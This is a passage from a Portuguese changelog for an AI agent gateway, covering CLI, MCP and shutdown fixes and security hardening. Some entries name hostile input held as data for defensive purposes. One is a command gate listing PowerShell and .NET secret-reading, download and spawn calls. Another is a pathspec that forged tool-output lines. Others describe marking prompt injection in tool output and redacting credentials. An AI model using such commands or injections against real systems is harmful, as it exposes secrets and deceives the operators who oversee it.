- O one-liner de instalação Windows (`irm + iex`) em `README.md` e `docs/installation.md` aponta agora para o espelho `raw.githubusercontent.com` (branch `main`), que serve o `install.ps1` como `text/plain` — `garraia.org` e o CDN de release do GitHub servem `application/octet-stream`, o que quebra a execução via `iex` (#1873). Espelhos restantes documentados, com nota do `content-type` de cada um.
- `bind_fail_closed_cli` nao flakeia mais em `Test (ubuntu-latest)` quando a janela de TIME_WAIT do gateway real de outro teste segura a porta: a prova da recusa passa a ser a saida (exit 78 + stderr), com bind com retry para confirmar que ninguem esta escutando, sem confundir TIME_WAIT com listener vivo.
- **Candidatos de skills coerentes entre CLI e gateway (#1903):** o endpoint `GET /api/learning/logs/candidates` passou a ler os dois escopos do registro pelo mesmo helper da CLI (`registry::scan_candidates_scoped`), então o candidato que `garra skills mine` grava em `~/.garra/skills/_candidates` deixa de sumir do Web Console. Cada item informa o escopo onde foi encontrado e os escopos seguem isolados. Quando o diretorio de trabalho e o proprio HOME (imagem oficial, `garra skills candidates` rodado de `~`), o escopo de projeto resolve para o mesmo diretorio do global e e ignorado, em vez de duplicar cada candidato.
- A raiz global de skills passou a resolver `HOME` com fallback para `USERPROFILE` (Windows) numa funcao compartilhada (`registry::home_dir`/`user_home_dir`); o handler de sessoes do gateway deixa de cair num `/tmp` inline quando a variavel falta (a raiz global de skills mantem o fallback antigo de `default_registry_opts`).
- Contagens honestas: `garra skills mine` e `garra skills candidates` separam arquivos encontrados, sessoes/candidatos validos e arquivos ignorados, com aviso acionavel no stderr nomeando o arquivo ilegivel. `mine` tambem distingue padroes detectados de arquivos novos (idempotencia) e sai com `EX_NOINPUT` (66) quando nenhum arquivo tem sessao valida. No JSON, `sessions` virou `session_files`/`sessions_valid`, e `candidates_dir` virou `global_candidates_dir`/`project_candidates_dir`.
- `garra skills list` mostra quando o escopo declarado no frontmatter diverge do diretorio onde a skill esta instalada.
- `garra skills mine` passa a morrer em silencio por SIGPIPE (`garra skills mine | head -1`) em vez de entrar em panico com stdout fechado: o minerador termina todas as escritas antes de imprimir.
- **`garra_status` abre o relatorio para o dono do bot no Telegram (#1905).** O relatorio restrito da #1347 existe porque, num canal de mensagens, quem pergunta pode ser qualquer um. Faltava o outro lado: o canal ja sabe quem e o dono pareado (`allowlist.is_owner`, o mesmo gate que decide quem pode falar) e essa prova nunca chegava ao `garra_status` — o dono, na propria instalacao e com a porta do operador fechada, recebia a versao sem patch e `providers`, `mcp_servers` e `working_dir` retidos. Agora o turno prova o dono **em chat privado** (grupo nao conta: o mesmo chat carrega outros membros) e o relatorio sai aberto; a prova fica isolada no proprio turno (endurecimento da #1910, sem marca compartilhada na sessao), a porta aberta continua negando o relatorio aberto, e quem nao e o dono continua restrito. A prova vale SO para o relatorio: o teto de capacidades do turno continua negando `bash`, escrita e envio de mensagem a superficie remota — nenhuma outra ferramenta ganha poder por causa dela. O relatorio passa a trazer tambem `upstream.repo` e `upstream.releases_api` (repositorio publico do produto), para o agente comparar a versao local com a release mais recente em vez de responder que nao tem a URL.
- **`repo_search`: o resultado vazio do ripgrep diz o que ficou de fora
  (#1909).** O `rg` pula o que `.gitignore`/`.ignore` cobrem e os arquivos
  ocultos, mas a resposta era so "No matches found in ..." — lida como "nao
  existe neste diretorio" mesmo quando o texto estava num arquivo ignorado
  ou oculto. O vazio do `rg` agora acrescenta essa ressalva. Os fallbacks
  (`grep -r`, `findstr /s`) leem tudo e por isso nao a carregam. Nenhum
  argumento de busca, raiz, jail ou modo mudou.
- **Mensagem de ferramenta nao entrega o caminho absoluto do host em turno
  restrito (#1909).** No turno restrito o `garra_status` ja retinha de
  proposito o `working_dir` da sessao (#1347). As mensagens de `list_dir`,
  `file_read` e `file_write` traziam esse mesmo caminho de volta: o cabecalho
  da listagem, o `describe()` dos erros e as linhas de sucesso/readonly do
  `file_write` mostravam o caminho absoluto resolvido sempre que o alvo caia
  FORA do `working_dir` da sessao. Agora essas quatro tools consultam o mesmo
  portao que o `repo_search` (`tool_context::pode_revelar_caminho_do_host`):
  alvo dentro do `working_dir` continua saindo relativo em qualquer turno;
  fora dele, o absoluto so sai no turno aberto, e no restrito sai
  `<outside the session's directory>`, com o argumento do modelo preservado
  em `pedido:`. Fail-closed fora de um turno despachado pelo runtime.
  **Alcance, sem exagero:** "turno restrito" e o modo com allowlist de tools
  (ou teto por principal que tenha) — nao "remetente remoto". Entao os modos
  `plan`, `search`, `edit`, `debug`, `review`, `architect` e `orchestrator`
  retem o caminho ate no `garra chat` local, e um modo sem allowlist (o
  `ask`) continua mostrando o caminho mesmo num canal remoto sem teto.
  `git_diff`/`code_review` (via `RepoDir::descricao`) e o pedido de
  confirmacao do `run_tests` ainda nao passam por este portao. Nenhuma raiz,
  jail, modo ou mensagem de recusa mudou; os logs do operador seguem com o
  caminho inteiro.
- **Listar e ler dizem quando o diretorio da sessao e que morreu (#1909).**
  Com o `working_dir` da sessao apontando para um caminho que nao existe mais
  (projeto movido, worktree removido), `list_dir` respondia com a recusa do
  jail ("acesso negado") e `file_read`, com "nao foi possivel ler metadados" —
  as duas leem como politica de seguranca ou arquivo ausente, quando a causa e
  a sessao. As duas tools passam a devolver a mesma frase que o `repo_search`
  ja devolvia desde a #1932: o diretorio da sessao nao esta acessivel (nao
  existe / nao e um diretorio), nada foi listado ou lido, e a acao e
  selecionar um projeto existente. A checagem so vale para caminho RELATIVO ao
  `working_dir` e roda antes do jail; caminho absoluto, `..`, symlink de fuga e
  a politica de raizes continuam exatamente como estavam, e o caminho da sessao
  nao entra na mensagem (#1626).
- **Aprovacao, ferramenta e pausa passam a ler o mesmo workspace do turno (#1912).**
  O runtime resolvia o diretorio efetivo tres vezes por turno (na aprovacao, em cada
  `ToolContext` e no registro da pausa); se o disco mudasse entre as leituras, a
  ferramenta rodava com um `working_dir` diferente daquele a que o "sim" estava
  vinculado, e a pausa era gravada para um destino que a ferramenta nao viu. Agora um
  snapshot preguicoso por turno (que guarda tambem o `None` de uma falha) e
  compartilhado pelos tres pontos nos caminhos batch, streaming e fallback para batch.
  Conversa sem ferramenta continua sem criar diretorio; `contexto_de_ferramenta` segue
  publico. O snapshot e uma string de caminho, nao um handle: nao elimina TOCTOU
  adversarial no sistema de arquivos. Id da chamada, principal escopado por bot e E2E
  real por Telegram/MCP seguem abertos na issue.
- **Servidor MCP stdio deixa de largar descendentes vivos (#1913).** Desconexao,
  restart, queda e falha de handshake so encerravam o processo que o gateway
  lancou; filhos e netos dele ficavam orfaos, e um descendente segurando o
  stdout do servidor morto escondia a queda. Agora cada servidor nasce lider do
  proprio grupo de processos e o grupo inteiro e encerrado junto — sempre com o
  lider ainda nao colhido, para um PID reciclado nunca ser atingido. No Linux,
  quem saiu do grupo (`setsid`) e achado por um marcador de ambiente por conexao
  e morto via `pidfd`, e os que o gateway adotou (PID 1 de container) sao
  colhidos em vez de virarem `<defunct>`. Cada encerramento registra motivo,
  duracao e se sobrou algum processo. Muda um comportamento: um launcher que sobe
  o servidor em segundo plano e sai passa a ser tratado como servidor que caiu —
  o servidor deve rodar em primeiro plano (`exec`).
- **Chamada MCP sem resultado deixa rastro (#1913).** Timeout, erro e chamada
  abandonada passam a registrar servidor, ferramenta, duracao e desfecho — sem
  argumentos nem resposta. O timeout e o abandono continuam cancelando so a
  propria chamada (`notifications/cancelled`), sem derrubar o servidor
  compartilhado; os testes novos fixam isso com duas chamadas simultaneas.
- **Desligamento do gateway deixa de esperar um canal para sempre (#1913).**
  O `disconnect_all` dos canais push era a unica chamada de limpeza sem prazo
  dentro de `shutdown_subsystems`: um `disconnect()` que nunca retornasse
  segurava o processo depois do `SIGTERM`, e o gateway so saia pelo `SIGKILL`
  da CLI — antes do cancelamento do WhatsApp vinculado e da limpeza final do
  processo. O encerramento dos canais agora tem teto de 5 s (TLS 10 s + MCP
  10 s + canais 5 s cabem no grace de 30 s da CLI), cobre tambem a espera pelo
  lock dos canais, avisa no log quando estoura e segue o desligamento.
- **Encerramento de servidor MCP conta cada processo uma vez (#1913).** O
  relatorio do encerramento somava o mesmo processo a cada passada de
  conferencia em que ele ainda aparecia vivo depois do `SIGKILL`, entao
  `mortos_por_marcador` saia inflado sob carga (5 no lugar de 1) e o teste do
  relatorio falhava de forma intermitente no CI da `main`. A contagem passa a
  ser por PID.
- **Requisicao HTTP pendurada deixa de segurar o desligamento do gateway (#1913).**
  O caminho HTTP puro drenava as conexoes sem prazo: uma unica requisicao que
  nao terminasse (stream longo, handler travado) segurava o servidor depois do
  `SIGTERM`, a limpeza de MCP e canais nao rodava, e o gateway so saia pelo
  `SIGKILL` da CLI. O dreno agora tem teto de 10 s, igual ao do TLS: passado
  isso as conexoes abertas sao largadas com aviso no log e o desligamento
  segue (dreno 10 s + MCP 10 s + canais 5 s cabem no grace de 30 s da CLI).
- **Pre-stop do `restart` com orcamento unico e sem PID reciclado (#1913).** Sem
  PID file, o pre-stop do `restart` (e do `start -d` que reinicia) encerrava os
  PIDs que o `lsof` listasse na porta um por um, cada um com os 30 s de grace
  inteiros: dois alvos custavam ate um minuto, e o segundo so recebia o
  `SIGTERM` depois de o primeiro sair. Agora todos recebem `SIGTERM` antes da
  espera e o orcamento e um so — a espera e coletiva e a escalada para `SIGKILL`
  tambem. O `stop` (que sempre olhou um PID so) e o resto da parada passam a
  conferir o start-time do processo (`/proc/<pid>/stat`, Linux): um PID
  reciclado durante a espera nunca e atingido, e conta como encerrado em vez de
  segurar o `stop` ate o fim do grace. Quando a identidade nao pode ser lida,
  vale o comportamento anterior (escalar); nas outras plataformas nada muda.
- **Gateway com TLS passa a encerrar de forma graciosa (#1913).** No caminho
  HTTPS (binario compilado com `--features tls`) o listener nao tinha gancho de
  encerramento: Ctrl+C e `SIGTERM` matavam o processo sem desconectar servidores
  MCP nem canais, e, desde que cada servidor MCP stdio tem grupo de processos
  proprio, os descendentes dele ficavam para tras. Agora o sinal para o
  listener, da ate 10 s para as conexoes abertas terminarem e segue para a
  mesma limpeza do caminho HTTP. O CI passa a compilar e testar a feature
  `tls`, que nenhum job exercitava.
- **CLI Unix amplia a espera pela limpeza do gateway antes do SIGKILL (#1913).**
  `stop`, `restart` e `uninstall` aguardam ate 30 s, em vez de 5 s, antes de
  escalar a parada, reservando tempo para o dreno TLS e a limpeza MCP. O retorno
  continua imediato quando o processo termina; um gateway travado pode levar
  aproximadamente 32 s para cair. Testes com processos sinteticos isolados cobrem
  limpeza lenta, retorno rapido, escalada e preservacao de outro dominio. Nao
  altera o Windows, nao limita o dreno HTTP/canais e nao garante contencao apos
  parada forcada.
- **Teste de parada da CLI deixa de travar a espera pelo SIGTERM (#1913).**
  A fixture Python dos testes de `stop` no Linux podia perder o SIGTERM
  entre o readiness e o `signal.pause()`. Agora ela bloqueia o sinal antes
  do readiness e espera com `sigwait`. Nao muda codigo de producao, prazos
  nem assercoes.
- **`repo_search` em sessao com diretorio de trabalho morto pausa na primeira
  recusa, e nao na terceira (#1909).** Quando o `working_dir` da sessao nao
  existe mais (projeto movido, worktree removido), o `repo_search` recusa
  igual com qualquer consulta, mas o circuit breaker tratava a recusa como
  erro generico e so abria depois de tres repeticoes identicas no turno: duas
  voltas de LLM gastas com uma resposta ja conhecida. A recusa passa a ser
  falha deterministica (`session_dir_unavailable`), como `no_roots` e
  `no_repository`: a ferramenta fica em pausa ate o fim do turno e o modelo
  recebe o motivo, sem caminho. Como `file_write` e `bash` podem criar o
  diretorio no meio do turno, o sucesso de qualquer um dos dois fecha essa
  pausa (e so essa). `file_read` e `list_dir` emitem a mesma frase, mas so
  para caminho relativo — um absoluto dentro de uma raiz declarada ainda pode
  dar certo — e por isso seguem na regra de tres repeticoes. Nenhuma raiz,
  jail, modo ou teto foi alterado.
- **Circuit breaker de diretorio morto solta a pausa quando o diretorio volta.** Quando o `working_dir` da sessao morria no meio do turno, `file_read` e `list_dir` acumulavam a recusa compartilhada (#1909) como erro generico e abriam o breaker por `Repetida` — e o sucesso do `file_write` que recriava o diretorio nao as soltava: ficavam barradas ate o turno seguinte. A pausa aberta pela MESMA frase da recusa agora e rastreada pela causa, e o sucesso de quem pode criar o diretorio (`file_write`, `bash`) fecha tambem ela. `Repetida` de outro erro continua intacta. (#1909)
- **Resposta de `git_diff`/`code_review` e pedido de confirmacao do `run_tests`
  deixam de entregar o caminho do host no turno restrito (#1909).** As duas
  superficies da familia da #1936 ficaram de fora daquele portao: a linha
  `Repositorio:` nomeava o CWD do processo do gateway sempre que a sessao nao
  tinha `working_dir` (o caso comum no Telegram), e o pedido de confirmacao do
  `run_tests` mostrava o diretorio resolvido absoluto. Num turno restrito o
  caminho agora ocupa o lugar do marcador `<outside the session's directory>`
  (ou a forma relativa, quando o alvo cai dentro do `working_dir` da sessao),
  pelo mesmo `pode_revelar_caminho_do_host`; no pedido do `run_tests` o
  marcador vem acompanhado do **pedido** (o argumento do modelo), para a
  aprovacao nao ficar cega. A procedencia continua nomeada (#1258) e a
  impressao digital da aprovacao continua presa ao caminho REAL — nenhuma
  raiz, jail, modo ou teto foi alterado, e o turno aberto do operador local ve
  o absoluto como antes.
  Limite conhecido, herdado do portao: "turno restrito" e a **forma da
  politica de tools** (allowlist ou teto por principal), nao a identidade do
  remetente — um modo sem allowlist, vindo de canal remoto e sem teto por
  principal, segue contando como aberto e mostra o caminho.
- **`git_diff` nao deixa mais o stderr do git desenhar uma linha da tool
  (#1909).** O git ecoa no stderr o pathspec que recusou, com as quebras de
  linha dele, e o `file_path` e texto do modelo: um
  `:(bogus)x\nIntervalo: ...` escrevia uma linha `Intervalo:` (ou
  `Repositorio:`) forjada na coluna zero, abaixo da verdadeira. O bloco
  `STDERR:` de `diff` e `status` agora sai com cada linha recuada e sem
  caractere de controle, pelo mesmo helper que o `code_review` ja usava
  (movido para `git_endurecido::stderr_recuado`). Muda a forma do bloco: o
  texto do git vem recuado em quatro espacos, e um stderr so de espacos nao
  abre mais o bloco. O stdout (o diff em si) nao e tocado; nenhuma raiz,
  jail, modo ou teto mudou.
- **Caminho que sai do diretorio da sessao por `..` deixa de aparecer como
  relativo no turno restrito (#1909).** A comparacao com o `working_dir` era
  so lexica: `<wd>/../vizinho/x` comecava pelo diretorio da sessao e saia como
  `../vizinho/x` nas mensagens de tool e no stderr do git repassado, nomeando
  um diretorio irmao. Um resto com `..` agora conta como fora, e no turno
  restrito sai o marcador. Nenhuma raiz, jail ou modo mudou; e so o texto
  exibido.
- **Recusa do git em `git_diff`/`code_review` deixa de entregar o caminho do
  host no turno restrito (#1909).** O git nomeia o diretorio por extenso nas
  proprias recusas (`cannot use bare repository '/abs'`, `dubious ownership in
  repository at '/abs'` e a sugestao `safe.directory /abs`), e esse stderr saia
  no corpo da resposta, logo abaixo da linha `Repositorio:` que ja retinha o
  caminho. Num turno restrito cada caminho absoluto do stderr agora sai
  relativo ao `working_dir` da sessao quando cai dentro dele (`.`,
  `.git/config`) e vira o marcador `<outside the session's directory>` quando
  nao, pelo mesmo `pode_revelar_caminho_do_host`; a causa da recusa continua dita e o turno
  aberto do operador local ve o texto do git inteiro, como antes. So o stderr
  e tocado: o stdout (o diff em si) e conteudo do repositorio e segue igual.
  Limite conhecido, herdado do portao: "turno restrito" e a forma da politica
  de tools, nao a identidade do remetente.
- **Ultimo componente com espaco nao fica mais solto no stderr do git em
  turno restrito (#1909).** Sem aspas, `/home/dono/Meus Projetos` saia como
  `<marcador> Projetos` no corpo de `git_diff`/`code_review` quando o git
  citava o repositorio da sessao. O caminho agora sai inteiro quando e o
  `working_dir` da sessao ou um ancestral dele. O disco nao e consultado, para
  nao virar oraculo de existencia; fora dessa linhagem segue o limite antigo.
  Nenhuma raiz, jail ou modo mudou; e so o texto exibido.
- **Fixture dos testes de parada nao mata processo alheio nem vaza o gateway sintetico (#1913).**
  O descendente sintetico passa a ser seguido por `pidfd` em vez de PID cru:
  depois que ele sai, um PID reciclado nao conta mais como "descendente vivo" e a
  limpeza do teste nao manda `SIGKILL` a outro processo. O gateway sintetico fica
  sob guarda desde o `spawn`, entao uma linha de prontidao invalida mata e colhe o
  processo em vez de deixa-lo vivo depois do teste. So testes; producao intacta.
- **Chamada cancelada nao vira mais evidencia de falha (#1915).** Quando o
  turno caia com uma ferramenta em andamento, o `ToolFinished` com
  `outcome: cancelled` era projetado por `evidence_from_event` como
  `EvidenceRef { success: false }`, e `detect_divergencia` acusava de
  contradicao uma alegacao de sucesso que o ledger nao tinha como desmentir.
  Agora a chamada cancelada nao gera evidencia: o resultado fica
  desconhecido, como ja acontecia na projecao da CLI (`nao_verificado`).
  Nenhum modo, teto, raiz ou jail mudou.
- **Testes de guarda para os 2 mutantes sobreviventes de `purge_pool.rs` no piloto de mutacao (garraia-auth).**
  O `PurgePool` recusava role nao-purge e redigia credenciais no `Debug`, mas nenhum
  teste cobria esses dois ramos: o mutante `!= -> ==` no guard de role e o
  `Debug for PurgePool -> {}` sobreviviam no piloto `cargo-mutants` (mutants.yml).
  O novo `tests/purge_pool_guard.rs` (feature `test-support`) mata os dois.
- **Web Console: o roteador nao despacha mais para nomes herdados de `Object.prototype` (#1996).**
  `navigate()` em `admin.html` filtrava a pagina com `if (!pages[page])`, e `pages` e um
  objeto literal: `#__proto__`, `#constructor` e `#toString` passavam. Abrir o painel em
  `/admin#__proto__` lancava `TypeError` e deixava a tela presa no "loading". O filtro
  agora e por posse propria (`Object.prototype.hasOwnProperty.call`), e qualquer nome que
  o mapa nao declare cai no dashboard. Sem execucao de codigo no caminho antigo — so o
  travamento da tela de quem abria o link —, mas o alerta CodeQL #17
  (`js/unvalidated-dynamic-method-call`) estava certo e a dispensa como falso-positivo
  nao. Spec nova `tests/playwright/admin-router-hash.spec.ts`.

### Security
- Excecao temporaria (expira 2026-12-31) para RUSTSEC-2026-0440 (astral-tokio-tar sem manutencao, apenas dev-dependency via testcontainers) em `deny.toml` e `.cargo/audit.toml`, para destravar o gate cargo-deny (#1667).
- **Conclusoes auditaveis: seguranca da superficie de resposta + E2E de divergencia (#1709).** O texto projetado no sumario de superficie (`resumo_de_claims` → `SurfaceSummary` → `/tool`) passa por redacao de credenciais (`[REDACTED]`) e saneamento de injecao de prompt (caracteres invisiveis removidos; conteudo hostil marcado como `[dado nao confiavel]`), com teto de tamanho por linha. Novos testes de seguranca cobrem nao-divulgacao de credenciais (GitHub PAT, header `Authorization`), marcacao de injecao via output de ferramenta e preservacao da classe de evidencia. E2E de divergencia pelo fio: alegacao de sucesso do modelo contra ledger que registrou falha e detectada como `AfirmaSucessoMasLedgerFalhou` (e `Sustentada` quando nao ha contradicao).
- **`cli_inspect` omite valores com marcador explícito de credencial (#1712).** Campos livres de provider/model que contenham cabeçalho de autorização com esquema Bearer/Basic ou atribuição rotulada de chave/token/segredo são substituídos por `[REDACTED]` por inteiro, em vez de expor texto parcial ao modelo.
- **Audio do Chatterbox so e baixado da origem configurada (#1754).** A URL do
  arquivo vinha do SSE do servidor Gradio e era baixada sem conferir o destino:
  uma resposta adulterada transformava o gateway num buscador de URL arbitraria.
  Agora ela tem de ter a mesma origem do `tts_endpoint`, sem credenciais na URL.
  Erros de STT/TTS (rotas `/api/stt`, `/api/tts` e `/api/voice/*`) deixam de
  ecoar o corpo do provedor, que pode conter chave, URL interna ou transcricao.
- Sanitizador de erros do provider: caracteres de controle e ANSI na frase do provider viram espaco, `status=` dentro da frase e neutralizado (nao falseia mais retry/mapeamento HTTP) e o `warn!` de falha de parsing do OpenAI loga so um resumo redigido (tamanho, content-type, 200 caracteres) em vez de ate 1000 caracteres do corpo cru (#1769, itens 1-3).
- **Gate de comandos cobre a familia .NET/PowerShell de leitura de ambiente, download e spawn (#1791).**
  `[Environment]::GetEnvironmentVariable(s)` (que com `'User'`/`'Machine'` le o
  ambiente persistente do registro, fora do scrub R3), `reg query HKCU\Environment`,
  `Get-ChildItem Env:` (o `printenv` do PowerShell), as chamadas `Download*`/`Upload*`
  do `WebClient`, `Start-BitsTransfer`/`bitsadmin` e `[Diagnostics.Process]::Start`
  passam a exigir confirmacao, no mesmo nivel de `os.environ`, `printenv` e `curl`.
  `Start-Process` e avaliado como wrapper: decide o programa que ele dispara, com os
  argumentos do `-ArgumentList` sem as aspas (`Start-Process notepad.exe` segue livre;
  `Start-Process git -ArgumentList 'push --force'` pede confirmacao). `$env:PATH` segue
  livre, como `echo $HOME`.
- **Atribuicao na frente do comando deixa de esconder o programa do gate (#1791).**
  `$r = iwr https://...` (PowerShell) e `FOO=1 curl ...` (POSIX) passavam livres em
  toda regra por programa, porque o primeiro token era o alvo da atribuicao. Agora
  recebem o tratamento do comando sem a atribuicao; `RUST_LOG=debug cargo run` segue
  livre, e `DEBUG=1 node server.js` passa a pedir confirmacao como `node server.js`.
- **Codigo pelo stdin e interpretador com versao no nome passam pelo gate (#1791).**
  `echo '...' | python3` e `python3.12 -c '...'` (e `py -3 -c` no Windows, `pypy3`,
  `perl5.36.0`, `nodejs`) passavam livres. Com isso o alias `import os as o; o.environ`
  fica como residuo aceito, sem ancora textual: o codigo so executa passando por um
  interpretador, e o interpretador e gated pelo programa, qualquer que seja o texto
  (decisao em `docs/security/hardening-decisions.md` secao 7). `kubectl exec` tem o
  mesmo tratamento do `docker exec` em todas as formas, fixado em teste.
- **`redact_secrets` redige credencial em query string (#1792).** Depois de `?`/`&`, o valor de parametros com nome de credencial (`token`, `access_token`, `refresh_token`, `id_token`, `api_key`, `apikey`, `key`, `sig`, `signature`, `X-Amz-Signature`, `X-Amz-Security-Token`, `password`, `pwd`, `passwd`, `secret`, `client_secret`, `auth`) vira `[REDACTED]`, mantendo o nome. O diagnostico de 3xx dos providers ecoa o `Location`, que o servidor remoto escolhe, e URL assinada ou callback de OAuth carregam o segredo ali sem prefixo reconhecivel. `key=`/`token=` fora de uma query continuam intocados, para nao redigir texto comum de log.
- Atualiza `rmcp` 3.3.0 -> 3.9.0, fechando RUSTSEC-2026-0457 (SSRF no cliente OAuth), RUSTSEC-2026-0461 (cache de schema ilimitado no servidor HTTP, alta) e RUSTSEC-2026-0462 (buffer de corpo ilimitado no cliente HTTP). `ServerInfo` (deprecado) vira `ServerConfig`.
- Exceção temporária (expira 2026-12-31, autorizada pelo dono na #1850) para RUSTSEC-2026-0459 — `libsqlite3-sys` 0.37.0 embarca SQLite < 3.54 (CVE-2026-119375, exposição local de memória via `-wal` forjado) — preso por `sqlx-sqlite` 0.9.0 (teto `<0.38`, sem release do sqlx que consuma a 0.39+). Espelhada em `deny.toml` + `.cargo/audit.toml`; o prazo é enforced pelo `check_deny_exceptions_expiry.py` no CI, e a entrada sai (não renova) quando o `sqlx-sqlite` subir o teto para `>= 0.39`.
- Dependencias: `rustix` 1.1.4 -> 1.1.6 no `Cargo.lock`, fechando RUSTSEC-2026-0486 (as funcoes de xattr marcavam bytes nao escritos como inicializados com buffer de tamanho zero). Era uma das duas causas do `Security Audit` vermelho na `main`; a outra, RUSTSEC-2026-0459 em `libsqlite3-sys`, segue aberta na #1850.
- Dependencias: `quinn-proto` 0.11.18 -> 0.11.19 e `quinn-udp` 0.5.14 -> 0.5.16 no `Cargo.lock`, fechando RUSTSEC-2026-0523/0524/0538 (token de retry longo pode entrar em panico ou esgotar memoria em cliente QUIC; frame MAX_STREAM_DATA pode abrir streams acima do limite; loop de recebimento pode girar apos datagrama truncado). Tira tres das quatro causas do `Security Audit` vermelho na `main`; a quarta, RUSTSEC-2026-0459 em `libsqlite3-sys`, segue aberta na #1850.
- Respostas do gateway passam a carregar `Strict-Transport-Security: max-age=31536000` quando o transporte efetivo é https — por TLS nativo (`gateway.tls_cert_path` / `gateway.tls_key_path` com a feature `tls`) ou por proxy TLS declarando `X-Forwarded-Proto: https`.
- O header vale também para respostas de erro (401/403/404/429): não há caminho de resposta servida em claro sem a instrução ao navegador.
- Sem `includeSubDomains` e sem `preload`: instalação self-hosted não controla o domínio inteiro e o preload é irreversível na prática.
- Instalação default em http puro (`127.0.0.1:3888`) não muda — nenhum header novo.
- **A prova do dono do Telegram que abre o relatorio do `garra_status` passa a valer so para o turno que a fez (#1910, fatia).** Desde a #1905 essa prova era um campo mutavel da sessao, compartilhado por qualquer turno concorrente na mesma sessao. Agora ela e contexto imutavel do turno: aberta so em volta do processamento de uma mensagem do Telegram (texto, streaming e voz), presa a instancia do gateway, a sessao e ao usuario, e conferida pela tool contra o contexto da chamada. Sem escopo, escopo sem prova, contexto divergente, contexto sem usuario ou task filha negam. O campo e o metodo da sessao foram removidos.
- Nada de execucao foi habilitado: o teto `Read` da superficie remota continua valendo no turno do dono, a prova nao entra na decisao de operador e nada muda em modos, sandbox, aprovacoes, `bash` ou MCP. Os demais criterios da #1910 (principal autenticado para concessao de execucao) seguem abertos.
- **Testes de dois processos provam que aprovacao nao sobrevive ao restart do gateway (#1912).**
  A regra ja existia (chave HMAC sorteada por processo, registros so em memoria), mas
  todo teste cunhava e conferia a impressao digital no mesmo processo: trocar a chave
  por uma constante passava verde. `runtime/tests/aprovacao_apos_restart.rs` reexecuta
  o binario de teste como "gateway A", recebe o marcador cunhado la e exige que o
  "gateway B" negue o "sim" sobre o historico reidratado, nos tres caminhos do runtime.
  O "sim" dentro do TTL e o `agent.approval: session` sao provados com um runtime novo
  (registros vazios), e uma guarda de fonte impede que chave ou registros passem a ler
  disco, banco ou ambiente. So testes; nenhum
  comportamento de producao muda. O percurso real por Telegram e MCP delegado segue
  aberto na issue.
- Vincula pendências e concessões lembradas de aprovação ao caminho efetivo do turno (comparação textual): trocar de workspace exige aprovação para aquele caminho. Preserva a criação preguiçosa de diretórios, o caminho legado sem escopo e não habilita execução remota (#1912).
- **Excecao com prazo para RUSTSEC-2026-0543/0555 (`chrono` e `chrono-tz`
  unmaintained) (#1938).** Os dois advisories apareceram no `cargo-deny` em
  2026-11-17 e reprovavam toda PR sem que nenhuma dependencia tivesse mudado.
  Sao so `unmaintained` (todas as versoes, sem upgrade seguro): nao e
  vulnerabilidade nem unsound. As duas IDs entram em `deny.toml` e
  `.cargo/audit.toml` com `EXPIRA 2026-12-31`, verificado por
  `scripts/security/check_deny_exceptions_expiry.py`. A saida de verdade e
  migrar para `jiff` ou `time`, que pede ADR e plano proprios.
- Seguranca: rusqlite 0.32 -> 0.39 (libsqlite3-sys 0.30.1 -> 0.37.0); `u64`/`usize` deixam de ser `ToSql`/`FromSql` e os dois pontos afetados convertem de forma explicita. Isto NAO fecha o RUSTSEC-2026-0459: a correcao exige `libsqlite3-sys` >= 0.39, e o `sqlx-sqlite 0.9.0` limita a crate a < 0.38 (so uma versao pode ligar `sqlite3`). O upgrade encurta o caminho ate la; o advisory segue aberto ate sair um `sqlx` compativel.
- **SQLite embutido sobe para a versao corrigida e a excecao do RUSTSEC-2026-0459
  sai (#1850).** O `sqlx` 0.9.1 (2026-11-18) subiu o teto do `libsqlite3-sys`
  de `<0.38` para `<0.41`, que era o que prendia o lock na 0.37.0 (SQLite
  < 3.54, CVE-2026-119375: memoria de page cache nao inicializada ao abrir um
  banco com `-wal` irmao de page size diferente). `rusqlite` vai de 0.39 para
  0.43 e o lock passa a `libsqlite3-sys` 0.40.0. A entrada temporaria some de
  `deny.toml` e do espelho em `.cargo/audit.toml` no mesmo commit, como a
  decisao do dono de 2026-11-13 pedia: remover, nao renovar.
- **wasmtime 50.0.2 fecha RUSTSEC-2026-0566..0573 (#1952).** Oito advisories
  da linha 50.0.1 usada pelo `garraia-plugins`: um guest Wasm podia abortar ou
  derrubar o host (ponteiro de heap GC desatualizado, builds sem `threads`/`gc`,
  reserva de heap GC desalinhada, `Caller::get_module_export` fora de chamada
  Wasm, cancelamento de stream/future pelo lado errado) e o host podia crescer
  memoria sem limite com escritas vazias (`wasmtime-wasi`, `wasmtime-wasi-http`).
  Bump so de lockfile; MSRV continua 1.97.
- **wasmtime 50.0.3 fecha RUSTSEC-2026-0587 (#1957).** `wasmtime-wasi` 50.0.2,
  usado pelo `garraia-plugins`, deixava um guest Wasm escapar do sandbox de
  filesystem no Windows com um componente de caminho prefixado por letra de
  drive. Bump so de lockfile; MSRV continua 1.97.
- **Sai a excecao do RUSTSEC-2026-0381 (`webpki-roots`), que nao suprimia mais
  nada (#1961).** O RustSec passou a listar o `webpki-roots` 0.26.11 como
  `unaffected` em 2026-10-21: ele e so um shim que reexporta as raizes da 1.x,
  e o lock ja resolve essa 1.x para a 1.0.10 (patched). A entrada some de
  `deny.toml` e do espelho em `.cargo/audit.toml` no mesmo commit, para que um
  eventual rebaixamento para versao afetada volte a ser apontado pelo
  `cargo-deny` e pelo `cargo audit`. Contribuicao de zyl71 (#1962).
- **url 2.5.9 fecha RUSTSEC-2026-0592 (#1971).** `Url::origin()` estourava a
  pilha com URLs `blob:` aninhadas na linha 2.5.8, puxada por `reqwest`,
  `sqlx`, `tauri` e pelo guard SSRF do `garraia-common`. Bump so de lockfile
  (`url` 2.5.8 -> 2.5.9, `form_urlencoded` 1.2.2 -> 1.2.3); nenhuma excecao
  adicionada.
- **cookie 0.18.3 fecha RUSTSEC-2026-0594 (#1973).** Nonces de cookies privados
  podiam se repetir em processos que fazem fork na linha 0.18.1, puxada pelo
  `tauri` (so a casca `garraia-desktop`). Bump so de lockfile (`cookie`
  0.18.1 -> 0.18.3); nenhuma excecao adicionada.
- **O corpo dos webhooks push passa a ter teto declarado, conferido antes do parse (#1987).**
  WhatsApp, LINE, Teams e Google Chat recebem o corpo como `Bytes` e fazem o
  `serde_json::from_slice` a mao, porque a autenticacao (HMAC sobre os bytes crus,
  ou JWT) tem de vir antes. O limite de tamanho era o default do Axum para `Bytes`
  — 2 MiB que ninguem escreveu e nenhum teste segurava: um `DefaultBodyLimit` mais
  largo posto no router por outro motivo alargaria os quatro webhooks junto. Agora
